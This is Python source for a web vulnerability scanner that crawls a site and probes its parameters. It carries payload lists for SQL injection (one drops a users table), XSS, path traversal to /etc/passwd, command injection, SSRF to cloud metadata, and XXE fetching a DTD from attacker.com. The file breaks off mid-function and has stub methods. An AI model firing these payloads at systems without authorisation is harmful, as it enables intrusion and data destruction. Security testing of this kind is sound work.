"""
Enterprise-Grade Web Vulnerability Scanner
Author: M Daud
GitHub: David-cmdki
Version: 2.0
License: MIT
Copyright (c) 2024 [M Daud]

Description: Comprehensive web application security scanner detecting OWASP Top 10 vulnerabilities
"""
import os
print(f"Files are being saved to: {os.getcwd()}")
import asyncio
import aiohttp
import requests
from bs4 import BeautifulSoup
from urllib.parse import urljoin, urlparse, parse_qs
import re
import json
import argparse
import sys
import time
from datetime import datetime
from typing import Dict, List, Set, Tuple, Optional
import logging
from colorama import init, Fore, Style
import hashlib
import ssl
import socket
import dns.resolver
import dns.exception
from concurrent.futures import ThreadPoolExecutor, as_completed
import csv
from reportlab.lib import colors
from reportlab.lib.pagesizes import letter
from reportlab.platypus import SimpleDocTemplate, Table, TableStyle, Paragraph, Spacer
from reportlab.lib.styles import getSampleStyleSheet
import warnings
warnings.filterwarnings('ignore')

# Initialize colorama for colored output
init(autoreset=True)

class WebVulnScanner:
    """
    Advanced Web Vulnerability Scanner with multi-threading and comprehensive reporting
    """

    def __init__(self, target_url: str, threads: int = 10, timeout: int = 10, proxy: str = None):
        """
        Initialize the scanner with target configuration

        Args:
            target_url: Target website URL
            threads: Number of concurrent threads
            timeout: Request timeout in seconds
            proxy: Proxy server (e.g., 'http://127.0.0.1:8080')
        """
        self.target_url = target_url.rstrip('/')
        self.threads = threads
        self.timeout = timeout
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate',
            'Connection': 'keep-alive',
            'Upgrade-Insecure-Requests': '1'
        })

        if proxy:
            self.session.proxies = {'http': proxy, 'https': proxy}

        self.visited_urls: Set[str] = set()
        self.vulnerabilities: List[Dict] = []
        self.forms: List[Dict] = []
        self.urls_with_params: List[str] = []
        self.js_files: List[str] = []
        self.cookies = {}
        self.scan_start_time = None
        self.scan_end_time = None

        # Configure logging
        logging.basicConfig(
            level=logging.INFO,
            format='%(asctime)s - %(levelname)s - %(message)s',
            handlers=[
                logging.FileHandler('scanner.log'),
                logging.StreamHandler()
            ]
        )
        self.logger = logging.getLogger(__name__)

        # Vulnerability payloads
        self.load_payloads()

    def load_payloads(self):
        """Load vulnerability testing payloads"""

        # SQL Injection payloads
        self.sql_payloads = [
            "' OR '1'='1",
            "' OR '1'='1' --",
            "' OR '1'='1' #",
            "' OR '1'='1'/*",
            "admin' --",
            "1' ORDER BY 1--+",
            "1' ORDER BY 100--+",
            "1' UNION SELECT NULL--+",
            "1' UNION SELECT NULL,NULL--+",
            "1' AND SLEEP(5)--+",
            "1' WAITFOR DELAY '00:00:05'--+",
            "' UNION SELECT @@version--+",
            "' UNION SELECT user,password FROM users--+",
            "'; DROP TABLE users--+"
        ]

        # XSS Payloads
        self.xss_payloads = [
            "<script>alert('XSS')</script>",
            "<img src=x onerror=alert('XSS')>",
            "<svg onload=alert('XSS')>",
            "javascript:alert('XSS')",
            "\"><script>alert('XSS')</script>",
            "'><script>alert('XSS')</script>",
            "<ScRiPt>alert('XSS')</ScRiPt>",
            "%3Cscript%3Ealert('XSS')%3C%2Fscript%3E",
            "<script>alert(document.cookie)</script>",
            "<iframe src=\"javascript:alert('XSS')\">",
            "<body onload=alert('XSS')>",
            "<input type=\"text\" value=\"\" onfocus=\"alert('XSS')\" autofocus>",
            "<details open ontoggle=alert('XSS')>"
        ]

        # Path Traversal payloads
        self.path_traversal_payloads = [
            "../../../etc/passwd",
            "..\\..\\..\\windows\\win.ini",
            "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
            "....//....//....//etc/passwd",
            "..;/..;/..;/etc/passwd"
        ]

        # Command Injection payloads
        self.cmd_injection_payloads = [
            "; ls",
            "| ls",
            "|| ls",
            "& ls",
            "&& ls",
            "`ls`",
            "$(ls)",
            "| whoami",
            "; whoami",
            "| cat /etc/passwd",
            "| dir"
        ]

        # LFI/RFI payloads
        self.file_inclusion_payloads = [
            "/etc/passwd",
            "../../../../etc/passwd",
            "php://filter/convert.base64-encode/resource=index.php",
            "expect://ls",
            "file:///etc/passwd"
        ]

        # SSRF payloads
        self.ssrf_payloads = [
            "http://169.254.169.254/latest/meta-data/",
            "http://localhost:8080",
            "http://127.0.0.1:22",
            "http://[::1]:80",
            "http://0.0.0.0:80"
        ]

        # XXE Payloads
        self.xxe_payloads = [
            '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM "file:///etc/passwd">]><root>&test;</root>',
            '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % remote SYSTEM "http://attacker.com/xxe.dtd">%remote;]><root/>'
        ]

        # SSTI Payloads
        self.ssti_payloads = [
            "{{7*7}}",
            "${7*7}",
            "<%= 7*7 %>",
            "{{7*'7'}}",
            "${7*'7'}",
            "{{config}}",
            "{{self.__class__.__mro__}}"
        ]

        # Open Redirect payloads
        self.open_redirect_payloads = [
            "//google.com",
            "https://google.com",
            "//attacker.com",
            "/\\google.com",
            "https:google.com",
            "javascript:alert(1)"
        ]

    def print_banner(self):
        """Display scanner banner"""
        banner = f"""
{Fore.CYAN}╔══════════════════════════════════════════════════════════════╗
║                                                              ║
║   {Fore.YELLOW}███████╗███████╗ ██████╗██╗   ██╗██████╗ ███████╗{Fore.CYAN}      ║
║   {Fore.YELLOW}██╔════╝██╔════╝██╔════╝██║   ██║██╔══██╗██╔════╝{Fore.CYAN}      ║
║   {Fore.YELLOW}███████╗█████╗  ██║     ██║   ██║██████╔╝█████╗  {Fore.CYAN}      ║
║   {Fore.YELLOW}╚════██║██╔══╝  ██║     ██║   ██║██╔══██╗██╔══╝  {Fore.CYAN}      ║
║   {Fore.YELLOW}███████║███████╗╚██████╗╚██████╔╝██║  ██║███████╗{Fore.CYAN}      ║
║   {Fore.YELLOW}╚══════╝╚══════╝ ╚═════╝ ╚═════╝ ╚═╝  ╚═╝╚══════╝{Fore.CYAN}      ║
║                                                              ║
║              {Fore.GREEN}Web Vulnerability Scanner v2.0{Fore.CYAN}                 ║
║            {Fore.MAGENTA}Enterprise Edition - OWASP Compliant{Fore.CYAN}            ║
╠══════════════════════════════════════════════════════════════╣
║  Target: {Fore.WHITE}{self.target_url:<45}{Fore.CYAN}║
║  Threads: {Fore.WHITE}{self.threads:<7}{Fore.CYAN} Timeout: {Fore.WHITE}{self.timeout:<7}{Fore.CYAN}║
║  Started: {Fore.WHITE}{datetime.now().strftime('%Y-%m-%d %H:%M:%S'):<42}{Fore.CYAN}║
╚══════════════════════════════════════════════════════════════╝{Style.RESET_ALL}
        """
        print(banner)

    def crawl_website(self) -> Tuple[Set[str], List[Dict]]:
        """
        Crawl the target website to discover URLs and forms

        Returns:
            Tuple of (discovered_urls, discovered_forms)
        """
        self.logger.info(f"Starting crawl of {self.target_url}")

        try:
            response = self.session.get(self.target_url, timeout=self.timeout, verify=False)
            soup = BeautifulSoup(response.text, 'html.parser')

            # Extract all links
            for link in soup.find_all('a', href=True):
                url = urljoin(self.target_url, link['href'])
                if url.startswith(self.target_url) and url not in self.visited_urls:
                    self.visited_urls.add(url)

            # Extract forms
            for form in soup.find_all('form'):
                form_action = form.get('action', '')
                form_method = form.get('method', 'get').upper()
                form_inputs = []

                for input_tag in form.find_all('input'):
                    input_name = input_tag.get('name', '')
                    input_type = input_tag.get('type', 'text')
                    if input_name:
                        form_inputs.append({
                            'name': input_name,
                            'type': input_type,
                            'value': input_tag.get('value', '')
                        })

                self.forms.append({
                    'action': urljoin(self.target_url, form_action),
                    'method': form_method,
                    'inputs': form_inputs
                })

            # Extract JavaScript files
            for script in soup.find_all('script', src=True):
                js_url = urljoin(self.target_url, script['src'])
                if js_url.startswith(self.target_url):
                    self.js_files.append(js_url)

            # Extract URLs with parameters
            parsed = urlparse(self.target_url)
            if parsed.query:
                self.urls_with_params.append(self.target_url)

            self.logger.info(f"Crawling complete. Found {len(self.visited_urls)} URLs and {len(self.forms)} forms")
            return self.visited_urls, self.forms

        except Exception as e:
            self.logger.error(f"Error during crawling: {str(e)}")
            return set(), []

    def test_sql_injection(self, url: str, param: str, value: str) -> bool:
        """
        Test for SQL injection vulnerabilities

        Returns:
            True if vulnerability found
        """
        original_response = self.session.get(url, timeout=self.timeout, verify=False)
        original_length = len(original_response.text)

        for payload in self.sql_payloads:
            try:
                # Test with payload
                test_params = {param: payload}
                response = self.session.get(url, params=test_params, timeout=self.timeout, verify=False)

                # Check for SQL errors
                sql_errors = [
                    "sql", "mysql", "syntax error", "unclosed quotation mark",
                    "you have an error in your sql", "warning: mysql",
                    "odbc", "driver", "db2", "postgresql", "oracle",
                    "microsoft ole db", "microsoft jet database engine"
                ]

                response_text = response.text.lower()
                if any(error in response_text for error in sql_errors):
                    self.add_vulnerability({
                        'type': 'SQL Injection',
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'severity': 'Critical',
                        'description': 'SQL injection vulnerability detected through error-based technique',
                        'remediation': 'Use parameterized queries/prepared statements, input validation, and least privilege database accounts'
                    })
                    return True

                # Time-based blind detection
                if 'SLEEP' in payload or 'WAITFOR' in payload:
                    start_time = time.time()
                    response = self.session.get(url, params=test_params, timeout=self.timeout + 10, verify=False)
                    response_time = time.time() - start_time

                    if response_time > 5:
                        self.add_vulnerability({
                            'type': 'Blind SQL Injection',
                            'url': url,
                            'parameter': param,
                            'payload': payload,
                            'severity': 'Critical',
                            'description': f'Time-based blind SQL injection detected with {response_time:.2f}s delay',
                            'remediation': 'Use parameterized queries and implement proper input validation'
                        })
                        return True

            except Exception as e:
                continue

        return False

    def test_xss(self, url: str, param: str, value: str) -> bool:
        """
        Test for Cross-Site Scripting vulnerabilities
        """
        for payload in self.xss_payloads:
            try:
                test_params = {param: payload}
                response = self.session.get(url, params=test_params, timeout=self.timeout, verify=False)

                # Check if payload is reflected in response
                if payload in response.text or payload.replace('<', '&lt;') in response.text:
                    self.add_vulnerability({
                        'type': 'Cross-Site Scripting (XSS)',
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'severity': 'High',
                        'description': 'Reflected XSS vulnerability detected',
                        'remediation': 'Implement proper output encoding, use Content Security Policy (CSP), and validate input'
                    })
                    return True

            except Exception as e:
                continue

        return False

    def test_path_traversal(self, url: str, param: str, value: str) -> bool:
        """
        Test for path traversal vulnerabilities
        """
        for payload in self.path_traversal_payloads:
            try:
                test_params = {param: payload}
                response = self.session.get(url, params=test_params, timeout=self.timeout, verify=False)

                # Check for sensitive file contents
                traversal_indicators = [
                    "root:", "daemon:", "bin:", "sys:", "[extensions]",
                    "boot loader", "Microsoft Windows", "[fonts]"
                ]

                response_text = response.text.lower()
                if any(indicator in response_text for indicator in traversal_indicators):
                    self.add_vulnerability({
                        'type': 'Path Traversal',
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'severity': 'High',
                        'description': 'Path traversal vulnerability allowing file system access',
                        'remediation': 'Implement proper input validation, use whitelist of allowed files, and avoid user input in file paths'
                    })
                    return True

            except Exception as e:
                continue

        return False

    def test_command_injection(self, url: str, param: str, value: str) -> bool:
        """
        Test for command injection vulnerabilities
        """
        for payload in self.cmd_injection_payloads:
            try:
                test_params = {param: payload}
                response = self.session.get(url, params=test_params, timeout=self.timeout, verify=False)

                # Check for command output in response
                cmd_indicators = [
                    "uid=", "gid=", "root:", "bin:", "daemon:",
                    "total", "drwxr", "-rw-r", "volume", "directory of"
                ]

                response_text = response.text.lower()
                if any(indicator in response_text for indicator in cmd_indicators):
                    self.add_vulnerability({
                        'type': 'Command Injection',
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'severity': 'Critical',
                        'description': 'OS command injection vulnerability detected',
                        'remediation': 'Avoid system calls with user input, use proper escaping, and implement input validation'
                    })
                    return True

            except Exception as e:
                continue

        return False

    def test_ssrf(self, url: str, param: str, value: str) -> bool:
        """
        Test for Server-Side Request Forgery
        """
        for payload in self.ssrf_payloads:
            try:
                test_params = {param: payload}
                response = self.session.get(url, params=test_params, timeout=self.timeout, verify=False)

                # Look for cloud metadata or internal service indicators
                ssrf_indicators = [
                    "instance-id", "ami-id", "public-keys", "security-credentials",
                    "localhost", "connection refused", "could not connect"
                ]

                response_text = response.text.lower()
                if any(indicator in response_text for indicator in ssrf_indicators):
                    self.add_vulnerability({
                        'type': 'Server-Side Request Forgery (SSRF)',
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'severity': 'High',
                        'description': 'SSRF vulnerability allowing internal network requests',
                        'remediation': 'Implement whitelist of allowed domains/IPs, validate URLs, and use network segmentation'
                    })
                    return True

            except Exception as e:
                continue

        return False

    def test_open_redirect(self, url: str, param: str, value: str) -> bool:
        """
        Test for open redirect vulnerabilities
        """
        for payload in self.open_redirect_payloads:
            try:
                test_params = {param: payload}
                response = self.session.get(url, params=test_params, timeout=self.timeout,
                                          allow_redirects=False, verify=False)

                # Check for redirect
                if response.status_code in [301, 302, 303, 307, 308]:
                    location = response.headers.get('Location', '')
                    if any(redirect_url in location for redirect_url in ['google.com', 'attacker.com']):
                        self.add_vulnerability({
                            'type': 'Open Redirect',
                            'url': url,
                            'parameter': param,
                            'payload': payload,
                            'severity': 'Medium',
                            'description': 'Open redirect vulnerability detected',
                            'remediation': 'Validate and whitelist redirect URLs, avoid user-controlled redirects'
                        })
                        return True

            except Exception as e:
                continue

        return False

    def check_security_headers(self):
        """Advanced security header analysis"""
        try:
            response = self.session.get(self.target_url, timeout=self.timeout, verify=False, allow_redirects=True)
            headers = response.headers

            # HSTS Check
            hsts = headers.get("Strict-Transport-Security")
            if not hsts:
                self.add_vulnerability({
                    'type': 'Missing HSTS Header',
                    'url': self.target_url,
                    'severity': 'Medium',
                    'description': 'HSTS header not implemented',
                    'remediation': 'Add Strict-Transport-Security with long max-age'
                })
            else:
                if "max-age" in hsts:
                    max_age_match = re.search(r"max-age=(\d+)", hsts)
                    if max_age_match:
                        max_age = int(max_age_match.group(1))
                        if max_age < 31536000:
                            self.add_vulnerability({
                                'type': 'Weak HSTS Configuration',
                                'url': self.target_url,
                                'severity': 'Low',
                                'description': 'HSTS max-age too low',
                                'remediation': 'Set max-age to at least 31536000'
                            })

            # CSP Check
            csp = headers.get("Content-Security-Policy")
            if not csp:
                self.add_vulnerability({
                    'type': 'Missing Content Security Policy',
                    'url': self.target_url,
                    'severity': 'High',
                    'description': 'CSP header not implemented',
                    'remediation': 'Implement strict CSP policy'
                })
            else:
                if "unsafe-inline" in csp or "unsafe-eval" in csp:
                    self.add_vulnerability({
                        'type': 'Weak CSP Configuration',
                        'url': self.target_url,
                        'severity': 'Medium',
                        'description': 'CSP allows unsafe-inline or unsafe-eval',
                        'remediation': 'Remove unsafe-inline and unsafe-eval from CSP'
                    })

            # X-Frame-Options
            if headers.get("X-Frame-Options") not in ["DENY", "SAMEORIGIN"]:
                self.add_vulnerability({
                    'type': 'Clickjacking Protection Weak',
                    'url': self.target_url,
                    'severity': 'Medium',
                    'description': 'Improper or missing X-Frame-Options',
                    'remediation': 'Set X-Frame-Options to DENY or SAMEORIGIN'
                })

        except Exception as e:
            self.logger.error(f"Header analysis error: {str(e)}")

    def check_cookie_security(self):
        """Advanced cookie security analysis"""
        try:
            response = self.session.get(self.target_url, timeout=self.timeout, verify=False)

            for cookie in response.cookies:
                cookie_str = str(cookie)
                issues = []

                if not cookie.secure:
                    issues.append("Missing Secure flag")

                if "HttpOnly" not in cookie_str:
                    issues.append("Missing HttpOnly flag")

                if "SameSite" not in cookie_str:
                    issues.append("Missing SameSite attribute")

                if issues:
                    self.add_vulnerability({
                        'type': 'Insecure Cookie Configuration',
                        'url': self.target_url,
                        'parameter': cookie.name,
                        'severity': 'Medium',
                        'description': ", ".join(issues),
                        'remediation': 'Set Secure, HttpOnly and SameSite attributes'
                    })

        except Exception as e:
            self.logger.error(f"Cookie analysis error: {str(e)}")

    def check_ssl_tls(self):
        """Check SSL/TLS configuration"""
        try:
            hostname = urlparse(self.target_url).hostname
            port = 443

            context = ssl.create_default_context()
            with socket.create_connection((hostname, port), timeout=self.timeout) as sock:
                with context.wrap_socket(sock, server_hostname=hostname) as ssock:
                    cert = ssock.getpeercert()

                    # Check certificate expiration
                    from datetime import datetime
                    not_after = cert['notAfter']
                    expiry_date = datetime.strptime(not_after, '%b %d %H:%M:%S %Y %Z')

                    if expiry_date < datetime.now():
                        self.add_vulnerability({
                            'type': 'Expired SSL Certificate',
                            'url': self.target_url,
                            'severity': 'High',
                            'description': f'SSL certificate expired on {not_after}',
                            'remediation': 'Renew the SSL certificate immediately'
                        })

                    # Check SSL/TLS version
                    version = ssock.version()
                    if version in ['TLSv1', 'TLSv1.1']:
                        self.add_vulnerability({
                            'type': 'Weak TLS Version',
                            'url': self.target_url,
                            'severity': 'High',
                            'description': f'Server supports outdated {version}',
                            'remediation': 'Disable TLS 1.0 and 1.1, enable TLS 1.2 and 1.3'
                        })

        except Exception as e:
            self.logger.error(f"Error checking SSL/TLS: {str(e)}")

    def check_directory_listing(self):
        """Check for directory listing vulnerabilities"""
        common_dirs = [
            '/admin', '/backup', '/uploads', '/images', '/css', '/js',
            '/temp', '/logs', '/config', '/includes', '/old', '/test',
            '/.git', '/.svn', '/.env', '/.aws', '/.ssh'
        ]

        with ThreadPoolExecutor(max_workers=self.threads) as executor:
            futures = []
            for directory in common_dirs:
                test_url = urljoin(self.target_url, directory)
                futures.append(executor.submit(self.check_single_directory, test_url))

            for future in as_completed(futures):
                future.result()

    def check_cors_misconfiguration(self):
        """Detect CORS misconfigurations"""
        try:
            headers = {
                "Origin": "https://evil.com"
            }

            response = self.session.get(self.target_url, headers=headers, timeout=self.timeout, verify=False)

            acao = response.headers.get("Access-Control-Allow-Origin")
            acac = response.headers.get("Access-Control-Allow-Credentials")

            if acao == "*" and acac == "true":
                self.add_vulnerability({
                    'type': 'Critical CORS Misconfiguration',
                    'url': self.target_url,
                    'severity': 'Critical',
                    'description': 'Wildcard origin with credentials allowed',
                    'remediation': 'Restrict Access-Control-Allow-Origin'
                })

            if acao == "https://evil.com":
                self.add_vulnerability({
                    'type': 'CORS Origin Reflection',
                    'url': self.target_url,
                    'severity': 'High',
                    'description': 'Server reflects arbitrary Origin header',
                    'remediation': 'Whitelist trusted domains'
                })

        except Exception as e:
            self.logger.error(f"CORS check error: {str(e)}")

    def check_single_directory(self, test_url: str):
        """Check a single directory for listing vulnerability"""
        try:
            response = self.session.get(test_url, timeout=self.timeout, verify=False)

            # Check for directory listing indicators
            if response.status_code == 200:
                content = response.text.lower()
                if 'index of' in content or 'directory listing' in content:
                    self.add_vulnerability({
                        'type': 'Directory Listing Enabled',
                        'url': test_url,
                        'severity': 'Medium',
                        'description': 'Directory listing is enabled, exposing file structure',
                        'remediation': 'Disable directory listing in web server configuration'
                    })
        except Exception as e:
            pass

    def add_vulnerability(self, vuln_info: Dict):
        """Add vulnerability to findings list"""
        if vuln_info not in self.vulnerabilities:  # Avoid duplicates
            self.vulnerabilities.append(vuln_info)
            severity_colors = {
                'Critical': Fore.RED + Style.BRIGHT,
                'High': Fore.RED,
                'Medium': Fore.YELLOW,
                'Low': Fore.CYAN
            }
            color = severity_colors.get(vuln_info.get('severity', 'Low'), Fore.WHITE)

            print(f"{color}[!] {vuln_info['type']} found at {vuln_info['url']}{Style.RESET_ALL}")
            self.logger.warning(f"Vulnerability found: {vuln_info['type']} at {vuln_info['url']}")

    def scan_parameters(self, url: str):
        """Scan URL parameters for vulnerabilities"""
        parsed = urlparse(url)
        params = parse_qs(parsed.query)

        for param_name, param_values in params.items():
            for param_value in param_values:
                # Test for various vulnerabilities
                self.test_sql_injection(url, param_name, param_value)
                self.test_xss(url, param_name, param_value)
                self.test_path_traversal(url, param_name, param_value)
                self.test_command_injection(url, param_name, param_value)
                self.test_ssrf(url, param_name, param_value)
                self.test_open_redirect(url, param_name, param_value)

    def scan_forms(self):
        """Scan forms for vulnerabilities"""
        for form in self.forms:
            for input_field in form['inputs']:
                if input_field['type'] in ['text', 'search', 'textarea']:
                    # Test form inputs
                    self.test_form_vulnerabilities(form, input_field)

    def test_form_vulnerabilities(self, form: Dict, input_field: Dict):
        """Test a form input for vulnerabilities"""
        # Implementation for POST form testing
        pass

    def generate_report(self, format: str = 'html'):
        """Generate comprehensive scan report"""
        timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')

        if format == 'html':
            self.generate_html_report(timestamp)
        elif format == 'json':
            self.generate_json_report(timestamp)
        elif format == 'csv':
            self.generate_csv_report(timestamp)
        elif format == 'pdf':
            self.generate_pdf_report(timestamp)

    def generate_html_report(self, timestamp: str):
        """Generate HTML report"""
        filename = f'scan_report_{timestamp}.html'

        html_template = f"""
        <!DOCTYPE html>
        <html>
        <head>
            <title>Web Vulnerability Scan Report</title>
            <style>
                body {{ font-family: Arial, sans-serif; margin: 20px; }}
                h1 {{ color: #333; }}
                h2 {{ color: #666; }}
                .summary {{ background: #f0f0f0; padding: 10px; border-radius: 5px; }}
                .vulnerability {{ margin: 10px 0; padding: 10px; border-left: 4px solid; }}
                .Critical {{ border-color: #ff0000; background: #ffe6e6; }}
                .High {{ border-color: #ff6600; background: #fff0e6; }}
                .Medium {{ border-color: #ffcc00; background: #fff9e6; }}
                .Low {{ border-color: #00cc00; background: #e6ffe6; }}
                table {{ border-collapse: collapse; width: 100%; }}
                th, td {{ border: 1px solid #ddd; padding: 8px; text-align: left; }}
                th {{ background-color: #f2f2f2; }}
            </style>
        </head>
        <body>
            <h1>Web Vulnerability Scan Report</h1>
            <div class="summary">
                <h2>Scan Summary</h2>
                <p><strong>Target:</strong> {self.target_url}</p>
                <p><strong>Scan Date:</strong> {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}</p>
                <p><strong>Duration:</strong> {self.scan_end_time - self.scan_start_time:.2f} seconds</p>
                <p><strong>Total Vulnerabilities Found:</strong> {len(self.vulnerabilities)}</p>
                <p><strong>URLs Discovered:</strong> {len(self.visited_urls)}</p>
                <p><strong>Forms Discovered:</strong> {len(self.forms)}</p>
            </div>

            <h2>Vulnerabilities by Severity</h2>
            <table>
                <tr>
                    <th>Severity</th>
                    <th>Count</th>
                </tr>
                <tr><td style="color: #ff0000;">Critical</td><td>{self.count_by_severity('Critical')}</td></tr>
                <tr><td style="color: #ff6600;">High</td><td>{self.count_by_severity('High')}</td></tr>
                <tr><td style="color: #ffcc00;">Medium</td><td>{self.count_by_severity('Medium')}</td></tr>
                <tr><td style="color: #00cc00;">Low</td><td>{self.count_by_severity('Low')}</td></tr>
            </table>

            <h2>Detailed Findings</h2>
            {self.generate_vulnerabilities_html()}

            <h2>Security Headers Analysis</h2>
            {self.generate_headers_html()}

            <h2>Recommendations</h2>
            <ul>
                <li>Fix all Critical and High severity issues immediately</li>
                <li>Implement Web Application Firewall (WAF)</li>
                <li>Regular security scanning and penetration testing</li>
                <li>Security awareness training for developers</li>
                <li>Keep all software and libraries updated</li>
            </ul>
        </body>
        </html>
        """

        with open(filename, 'w') as f:
            f.write(html_template)

        self.logger.info(f"HTML report generated: {filename}")

    def generate_json_report(self, timestamp: str):
        """Generate JSON report"""
        filename = f'scan_report_{timestamp}.json'

        report_data = {
            'scan_info': {
                'target': self.target_url,
                'timestamp': datetime.now().isoformat(),
                'duration': self.scan_end_time - self.scan_start_time,
                'total_vulnerabilities': len(self.vulnerabilities)
            },
            'statistics': {
                'urls_discovered': len(self.visited_urls),
                'forms_discovered': len(self.forms),
                'js_files': len(self.js_files),
                'severity_counts': {
                    'Critical': self.count_by_severity('Critical'),
                    'High': self.count_by_severity('High'),
                    'Medium': self.count_by_severity('Medium'),
                    'Low': self.count_by_severity('Low')
                }
            },
            'vulnerabilities': self.vulnerabilities,
            'urls': list(self.visited_urls),
            'forms': self.forms
        }

        with open(filename, 'w') as f:
            json.dump(report_data, f, indent=2)

        self.logger.info(f"JSON report generated: {filename}")

    def generate_csv_report(self, timestamp: str):
        """Generate CSV report"""
        filename = f'scan_report_{timestamp}.csv'

        with open(filename, 'w', newline='') as f:
            writer = csv.writer(f)
            writer.writerow(['Type', 'URL', 'Parameter', 'Severity', 'Description', 'Remediation'])

            for vuln in self.vulnerabilities:
                writer.writerow([
                    vuln.get('type', ''),
                    vuln.get('url', ''),
                    vuln.get('parameter', ''),
                    vuln.get('severity', ''),
                    vuln.get('description', ''),
                    vuln.get('remediation', '')
                ])

        self.logger.info(f"CSV report generated: {filename}")

    def generate_pdf_report(self, timestamp: str):
        """Generate PDF report"""
        filename = f'scan_report_{timestamp}.pdf'

        doc = SimpleDocTemplate(filename, pagesize=letter)
        styles = getSampleStyleSheet()
        story = []

        # Title
        story.append(Paragraph("Web Vulnerability Scan Report", styles['Title']))
        story.append(Spacer(1, 12))

        # Summary
        story.append(Paragraph(f"Target: {self.target_url}", styles['Normal']))
        story.append(Paragraph(f"Date: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}", styles['Normal']))
        story.append(Paragraph(f"Vulnerabilities Found: {len(self.vulnerabilities)}", styles['Normal']))
        story.append(Spacer(1, 12))

        # Vulnerabilities table
        data = [['Type', 'Severity', 'URL']]
        for vuln in self.vulnerabilities[:50]:  # Limit to 50 for PDF
            data.append([
                vuln.get('type', '')[:30],
                vuln.get('severity', ''),
                vuln.get('url', '')[:30]
            ])

        table = Table(data)
        table.setStyle(TableStyle([
            ('BACKGROUND', (0, 0), (-1, 0), colors.grey),
            ('TEXTCOLOR', (0, 0), (-1, 0), colors.whitesmoke),
            ('ALIGN', (0, 0), (-1, -1), 'CENTER'),
            ('FONTNAME', (0, 0), (-1, 0), 'Helvetica-Bold'),
            ('FONTSIZE', (0, 0), (-1, 0), 14),
            ('BOTTOMPADDING', (0, 0), (-1, 0), 12),
            ('BACKGROUND', (0, 1), (-1, -1), colors.beige),
            ('GRID', (0, 0), (-1, -1), 1, colors.black)
        ]))

        story.append(table)
        doc.build(story)

        self.logger.info(f"PDF report generated: {filename}")

    def count_by_severity(self, severity: str) -> int:
        """Count vulnerabilities by severity"""
        return sum(1 for v in self.vulnerabilities if v.get('severity') == severity)

    def generate_vulnerabilities_html(self) -> str:
        """Generate HTML for vulnerabilities section"""
        html = ""
        for vuln in self.vulnerabilities:
            severity = vuln.get('severity', 'Low')
            html += f"""
            <div class="vulnerability {severity}">
                <h3>{vuln.get('type', 'Unknown')} - {severity}</h3>
                <p><strong>URL:</strong> {vuln.get('url', 'N/A')}</p>
                <p><strong>Parameter:</strong> {vuln.get('parameter', 'N/A')}</p>
                <p><strong>Description:</strong> {vuln.get('description', 'N/A')}</p>
                <p><strong>Remediation:</strong> {vuln.get('remediation', 'N/A')}</p>
            </div>
            """
        return html

    def generate_headers_html(self) -> str:
        """Generate HTML for headers analysis"""
        html = "<table>"
        html += "<tr><th>Header</th><th>Status</th><th>Recommendation</th></tr>"

        try:
            response = self.session.get(self.target_url, timeout=self.timeout, verify=False)
            headers = response.headers

            security_headers = [
                'Strict-Transport-Security',
                'Content-Security-Policy',
                'X-Content-Type-Options',
                'X-Frame-Options',
                'X-XSS-Protection',
                'Referrer-Policy',
                'Permissions-Policy'
            ]

            for header in security_headers:
                status = headers.get(header, 'Missing')
                color = 'green' if status != 'Missing' else 'red'
                html += f"<tr><td>{header}</td><td style='color: {color};'>{status}</td><td>Implement if missing</td></tr>"

        except Exception as e:
            html += f"<tr><td colspan='3'>Error analyzing headers: {str(e)}</td></tr>"

        html += "</table>"
        return html

    async def run_async_scans(self):
        """Run asynchronous scans for better performance"""
        tasks = []
        async with aiohttp.ClientSession() as session:
            for url in self.visited_urls:
                if '=' in url:  # URLs with parameters
                    tasks.append(self.async_scan_url(session, url))

            if tasks:
                await asyncio.gather(*tasks)

    async def async_scan_url(self, session: aiohttp.ClientSession, url: str):
        """Async URL scanner"""
        try:
            async with session.get(url, timeout=self.timeout, ssl=False) as response:
                text = await response.text()
                # Async vulnerability checks here
        except Exception as e:
            pass

    def run(self):
        """Main execution method"""
        self.scan_start_time = time.time()
        self.print_banner()

        print(f"\n{Fore.CYAN}[*] Starting comprehensive security scan...{Style.RESET_ALL}\n")

        # Phase 1: Crawling
        print(f"{Fore.YELLOW}[+] Phase 1: Crawling website...{Style.RESET_ALL}")
        self.crawl_website()

        # Phase 2: Security Headers Check
        print(f"{Fore.YELLOW}[+] Phase 2: Checking security headers...{Style.RESET_ALL}")
        self.check_security_headers()

        # Phase 3: Cookie Security
        print(f"{Fore.YELLOW}[+] Phase 3: Analyzing cookies...{Style.RESET_ALL}")
        self.check_cookie_security()

        # Phase 4: SSL/TLS Check
        print(f"{Fore.YELLOW}[+] Phase 4: Checking SSL/TLS configuration...{Style.RESET_ALL}")
        self.check_ssl_tls()

        # Phase 5: Directory Listing Check
        print(f"{Fore.YELLOW}[+] Phase 5: Checking for directory listing...{Style.RESET_ALL}")
        self.check_directory_listing()

        # Phase 6: Parameter Scanning
        print(f"{Fore.YELLOW}[+] Phase 6: Scanning URL parameters...{Style.RESET_ALL}")
        with ThreadPoolExecutor(max_workers=self.threads) as executor:
            futures = []
            for url in self.visited_urls:
                if '?' in url:
                    futures.append(executor.submit(self.scan_parameters, url))

            for future in as_completed(futures):
                future.result()

        # Phase 7: Form Scanning
        if self.forms:
            print(f"{Fore.YELLOW}[+] Phase 7: Scanning forms...{Style.RESET_ALL}")
            self.scan_forms()

        self.scan_end_time = time.time()

        # Summary
        print(f"\n{Fore.GREEN}╔══════════════════════════════════════════════════════════════╗{Style.RESET_ALL}")
        print(f"{Fore.GREEN}║                      SCAN COMPLETE                            ║{Style.RESET_ALL}")
        print(f"{Fore.GREEN}╠══════════════════════════════════════════════════════════════╣{Style.RESET_ALL}")
